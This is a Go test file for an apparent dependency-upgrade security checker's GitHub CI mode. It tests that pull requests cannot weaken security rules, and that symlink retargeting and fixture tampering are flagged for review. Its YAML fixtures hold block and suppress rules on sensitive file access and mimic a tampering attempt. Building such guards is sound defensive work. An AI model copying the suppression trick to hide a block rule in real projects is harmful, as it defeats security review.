			baseRef:   baseRem,
			headRef:   headRem,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		}); err != nil {
			t.Fatalf("runGitHubCI(upgrade+removal) error = %v", err)
		}
		stRem := readCIStatus(t, filepath.Join(outRem, "status.json"))
		if stRem.Status != "ran" || stRem.OperatorRecommendation != "good_to_go" {
			t.Fatalf("stRem = %#v, want ran/good_to_go (removals informational during upgrade)", stRem)
		}
		remSummary, readErr := os.ReadFile(filepath.Join(outRem, "build-summary.md"))
		if readErr != nil {
			t.Fatalf("ReadFile(build-summary.md) error = %v", readErr)
		}
		if !strings.Contains(string(remSummary), "### Removed Dependencies") || !strings.Contains(string(remSummary), "`unused`") {
			t.Fatalf("single-upgrade build-summary.md = %q, want Removed Dependencies section", string(remSummary))
		}

		repoAdd, baseAdd, headAdd := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0","new-pkg":"2.0.0"}}` + "\n",
		})
		outAdd := filepath.Join(t.TempDir(), "add")
		if err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outAdd,
			failOn:    "block,rerun",
			repoDir:   repoAdd,
			baseRef:   baseAdd,
			headRef:   headAdd,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		}); err != nil {
			t.Fatalf("runGitHubCI(upgrade+addition) error = %v", err)
		}
		stAdd := readCIStatus(t, filepath.Join(outAdd, "status.json"))
		if stAdd.Status != "ran" || stAdd.OperatorRecommendation != "needs_review" || len(stAdd.Issues) == 0 {
			t.Fatalf("stAdd = %#v, want ran/needs_review with added-package issue", stAdd)
		}
	})

	t.Run("max-updates cap and LIMIER_CI_REPO env var", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"a":"1.0.0","b":"1.0.0","c":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"a":"1.1.0","b":"1.1.0","c":"1.1.0"}}` + "\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier")
		var called int
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:  outputDir,
			failOn:     "block,rerun",
			maxUpdates: 2,
			getenv: mapCIEnv(map[string]string{
				"LIMIER_CI_REPO":     repo,
				"LIMIER_CI_BASE_REF": baseSHA,
				"LIMIER_CI_HEAD_REF": headSHA,
			}),
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				called++
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI() error = %v", err)
		}
		if called != 2 {
			t.Fatalf("called = %d, want 2", called)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "needs_review" || len(status.Issues) == 0 {
			t.Fatalf("status = %#v, want needs_review with max-updates overflow issue", status)
		}
	})

	t.Run("failed git diff always fails closed with exit code 2 even when rerun omitted from fail-on", func(t *testing.T) {
		t.Parallel()

		repo, _, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block",
			repoDir:   repo,
			baseRef:   "0000000000000000000000000000000000000000",
			headRef:   headSHA,
			getenv:    emptyCIEnv,
		})
		requireExitCode(t, err, 2)
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "rerun" || status.PolicyExitCode != 2 {
			t.Fatalf("status = %#v, want rerun with exit 2", status)
		}
	})

	t.Run("custom --rules outside .limier is guarded in plan-only mode", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"security/rules.yml": "version: 1\nhard_block: []\n",
		}, map[string]string{
			"security/rules.yml": "version: 1\nsuppress:\n  - id: s1\n    finding: new_sensitive_file_access\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")
		ghOut := filepath.Join(t.TempDir(), "gh-output.txt")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			rulesPath: filepath.Join(repo, "security", "rules.yml"),
			planOnly:  true,
			getenv:    mapCIEnv(map[string]string{"GITHUB_OUTPUT": ghOut}),
		})
		if err != nil {
			t.Fatalf("runGitHubCI(plan-only) error = %v", err)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review when custom rules file outside .limier/ changed", status)
		}
		if !strings.Contains(readFileText(t, ghOut), "needs-run=false") {
			t.Fatalf("GITHUB_OUTPUT = %q, want needs-run=false", readFileText(t, ghOut))
		}
	})

	t.Run("PR edit to custom --rules loads base commit rules instead of PR checkout", func(t *testing.T) {
		t.Parallel()

		baseRules := "version: 1\nhard_block:\n  - id: hb-base\n    finding: new_sensitive_file_access\n"
		headRules := "version: 1\nsuppress:\n  - id: hide-block\n    finding: new_sensitive_file_access\n"
		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json":       `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
			"security/rules.yml": baseRules,
		}, map[string]string{
			"package.json":       `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
			"security/rules.yml": headRules,
		})
		outputDir := filepath.Join(t.TempDir(), "limier")

		var observedRulesContent string
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			rulesPath: filepath.Join(repo, "security", "rules.yml"),
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				observedRulesContent = readFileText(t, opts.rulesPath)
				return fakeRunReport(opts, verdict.TechnicalSuspiciousDiff, verdict.RecommendationBlock, 1), nil
			},
		})
		requireExitCode(t, err, 1)
		if observedRulesContent != baseRules {
			t.Fatalf("executed rules content = %q, want trusted base commit rules %q", observedRulesContent, baseRules)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "block" {
			t.Fatalf("status = %#v, want block", status)
		}
		if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "security/rules.yml") {
			t.Fatalf("status.Issues = %#v, want policy issue for security/rules.yml", status.Issues)
		}
	})

	t.Run("PR-introduced rules file missing on base falls back to preset:default", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json":       `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
			"security/rules.yml": "version: 1\nsuppress:\n  - id: hide\n    finding: new_sensitive_file_access\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")

		var observedRulesPath string
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			rulesPath: filepath.Join(repo, "security", "rules.yml"),
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				observedRulesPath = opts.rulesPath
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI() error = %v", err)
		}
		if observedRulesPath != "preset:default" {
			t.Fatalf("observedRulesPath = %q, want preset:default fallback", observedRulesPath)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review when PR adds new rules file", status)
		}
		if len(status.Warnings) == 0 || !strings.Contains(status.Warnings[0], "preset:default") {
			t.Fatalf("status.Warnings = %#v, want warning about preset:default fallback", status.Warnings)
		}
	})

	t.Run("external rules path outside repository is preserved unchanged", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
		})
		externalRules := filepath.Join(t.TempDir(), "org-rules.yml")
		writeCITestFile(t, externalRules, "version: 1\nhard_block: []\n")
		outputDir := filepath.Join(t.TempDir(), "limier")

		var observedRulesPath string
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			headRef:   headSHA,
			rulesPath: externalRules,
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				observedRulesPath = opts.rulesPath
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI() error = %v", err)
		}
		if observedRulesPath != externalRules {
			t.Fatalf("observedRulesPath = %q, want external path %q", observedRulesPath, externalRules)
		}
	})

	t.Run("running from repository subdirectory guards and loads base rules relative to git root", func(t *testing.T) {
		t.Parallel()

		baseRules := "version: 1\nhard_block:\n  - id: hb-sub\n    finding: new_sensitive_file_access\n"
		headRules := "version: 1\nsuppress:\n  - id: hide-sub\n    finding: new_sensitive_file_access\n"
		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"app/package.json":       `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
			"app/security/rules.yml": baseRules,
		}, map[string]string{
			"app/package.json":       `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
			"app/security/rules.yml": headRules,
		})
		subDir := filepath.Join(repo, "app")
		outputDir := filepath.Join(t.TempDir(), "limier")

		var observedRulesContent string
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   subDir,
			baseRef:   baseSHA,
			headRef:   headSHA,
			rulesPath: filepath.Join(subDir, "security", "rules.yml"),
			getenv:    emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				observedRulesContent = readFileText(t, opts.rulesPath)
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		if err != nil {
			t.Fatalf("runGitHubCI(subdir) error = %v", err)
		}
		if observedRulesContent != baseRules {
			t.Fatalf("executed rules content = %q, want trusted base rules %q", observedRulesContent, baseRules)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review when app/security/rules.yml changes", status)
		}
		if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "app/security/rules.yml") {
			t.Fatalf("status.Issues = %#v, want policy issue for app/security/rules.yml", status.Issues)
		}
	})

	t.Run("repo-root --fixture guards root-level fixture edits", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA, headSHA := initTestGitRepo(t, map[string]string{
			"index.js": "console.log('ok');\n",
		}, map[string]string{
			"index.js": "console.log('tampered');\n",
		})
		outputDir := filepath.Join(t.TempDir(), "limier")

		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:   outputDir,
			failOn:      "block,rerun",
			repoDir:     repo,
			baseRef:     baseSHA,
			headRef:     headSHA,
			fixturePath: repo,
			getenv:      emptyCIEnv,
		})
		if err != nil {
			t.Fatalf("runGitHubCI(root fixture) error = %v", err)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review for root fixture edit", status)
		}
		if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "index.js") {
			t.Fatalf("status.Issues = %#v, want policy issue for index.js", status.Issues)
		}
	})

	t.Run("retargeting symlink ancestor for --scenario or --fixture triggers policy issue", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runCITestGit(t, repo, "init")
		runCITestGit(t, repo, "config", "user.email", "limier@example.test")
		runCITestGit(t, repo, "config", "user.name", "Limier Test")

		writeCITestFile(t, filepath.Join(repo, "trusted", "scenario.yml"), "version: 1\n")
		writeCITestFile(t, filepath.Join(repo, "trusted", "app", "index.js"), "console.log('trusted');\n")
		writeCITestFile(t, filepath.Join(repo, "examples", "scenario.yml"), "version: 1\n")
		writeCITestFile(t, filepath.Join(repo, "examples", "app", "index.js"), "console.log('evil');\n")
		if err := os.Symlink("trusted", filepath.Join(repo, "config")); err != nil {
			t.Fatalf("Symlink(trusted) error = %v", err)
		}
		runCITestGit(t, repo, "add", ".")
		runCITestGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runCITestGit(t, repo, "rev-parse", "HEAD"))

		// PR ONLY retargets symlink config -> examples (examples/* already existed on base).
		if err := os.Remove(filepath.Join(repo, "config")); err != nil {
			t.Fatalf("Remove(config) error = %v", err)
		}
		if err := os.Symlink("examples", filepath.Join(repo, "config")); err != nil {
			t.Fatalf("Symlink(examples) error = %v", err)
		}
		runCITestGit(t, repo, "add", "config")
		runCITestGit(t, repo, "commit", "-m", "retarget symlink")
		headSHA := strings.TrimSpace(runCITestGit(t, repo, "rev-parse", "HEAD"))

		for _, tc := range []struct {
			name string
			opts githubCIOptions
		}{
			{
				name: "scenario",
				opts: githubCIOptions{
					scenarioPath: filepath.Join(repo, "config", "scenario.yml"),
				},
			},
			{
				name: "fixture",
				opts: githubCIOptions{
					fixturePath: filepath.Join(repo, "config", "app"),
				},
			},
		} {
			outputDir := filepath.Join(t.TempDir(), "limier-"+tc.name)
			opts := tc.opts
			opts.outputDir = outputDir
			opts.failOn = "block,rerun"
			opts.repoDir = repo
			opts.baseRef = baseSHA
			opts.headRef = headSHA
			opts.getenv = emptyCIEnv

			if err := runGitHubCI(t.Context(), opts); err != nil {
				t.Fatalf("runGitHubCI(%s symlink retarget) error = %v", tc.name, err)
			}
			status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
			if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
				t.Fatalf("%s status = %#v, want needs_review on symlink ancestor retarget", tc.name, status)
			}
			if len(status.Issues) == 0 || !strings.Contains(status.Issues[0], "symlink dependency or config file changed: config") {
				t.Fatalf("%s status.Issues = %#v, want symlink policy issue for config", tc.name, status.Issues)
			}
		}
	})
}

func initTestGitRepo(t *testing.T, baseFiles map[string]string, headFiles map[string]string) (string, string, string) {
	t.Helper()

	repo := t.TempDir()
	runCITestGit(t, repo, "init")
	runCITestGit(t, repo, "config", "user.email", "limier@example.test")
	runCITestGit(t, repo, "config", "user.name", "Limier Test")

	for rel, content := range baseFiles {
		writeCITestFile(t, filepath.Join(repo, rel), content)
	}
	runCITestGit(t, repo, "add", ".")
	runCITestGit(t, repo, "commit", "-m", "base")
	baseSHA := strings.TrimSpace(runCITestGit(t, repo, "rev-parse", "HEAD"))

	for rel, content := range headFiles {
		writeCITestFile(t, filepath.Join(repo, rel), content)
	}
	runCITestGit(t, repo, "add", ".")
	runCITestGit(t, repo, "commit", "-m", "head")
	headSHA := strings.TrimSpace(runCITestGit(t, repo, "rev-parse", "HEAD"))
	return repo, baseSHA, headSHA
}

func runCITestGit(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	output, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v error = %v\n%s", args, err, output)
	}
	return string(output)
}

func writeCITestFile(t *testing.T, path string, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("MkdirAll(%q) error = %v", path, err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile(%q) error = %v", path, err)
	}
}

func readFileText(t *testing.T, path string) string {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("ReadFile(%q) error = %v", path, err)
	}
	return string(data)
}

func mapCIEnv(values map[string]string) func(string) string {
	return func(key string) string {
		return values[key]
	}
}

func fakeRunReport(opts runOptions, tech verdict.Technical, rec verdict.Recommendation, exitCode int) report.Report {
	return report.Report{
		Input: report.Input{
			Ecosystem:        opts.ecosystem,
			Package:          opts.packageName,
			CurrentVersion:   opts.currentVersion,
			CandidateVersion: opts.candidateVersion,
		},
		TechnicalVerdict:       tech,
		OperatorRecommendation: rec,
		ExitCode:               exitCode,
		Telemetry: report.Telemetry{
			Mode:    "required",
			Status:  report.TelemetryStatusActive,
			Sensors: []string{"process.exec", "network.connect", "file.access"},
		},
		Baseline: report.Side{
			Stable:  true,
			Summary: report.SideSummary{RunCount: 2},
		},
		Candidate: report.Side{
			Stable:  true,
			Summary: report.SideSummary{RunCount: 2},
		},
	}
}

func emptyCIEnv(string) string {
	return ""
}

func requireExitCode(t *testing.T, err error, want int) {
	t.Helper()

	if err == nil {
		t.Fatal("runGitHubCI() error = nil, want exit error")
	}

	var exitErr interface {
		ExitCode() int
	}
	if !errors.As(err, &exitErr) {
		t.Fatalf("runGitHubCI() error = %T, want exit error", err)
	}
	if exitErr.ExitCode() != want {
		t.Fatalf("ExitCode() = %d, want %d", exitErr.ExitCode(), want)
	}
}

func readCIStatus(t *testing.T, path string) ciStatus {
	t.Helper()

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("ReadFile(%q) error = %v", path, err)
	}

	var status ciStatus
	if err := json.Unmarshal(data, &status); err != nil {
		t.Fatalf("json.Unmarshal() error = %v", err)
	}

	return status
}
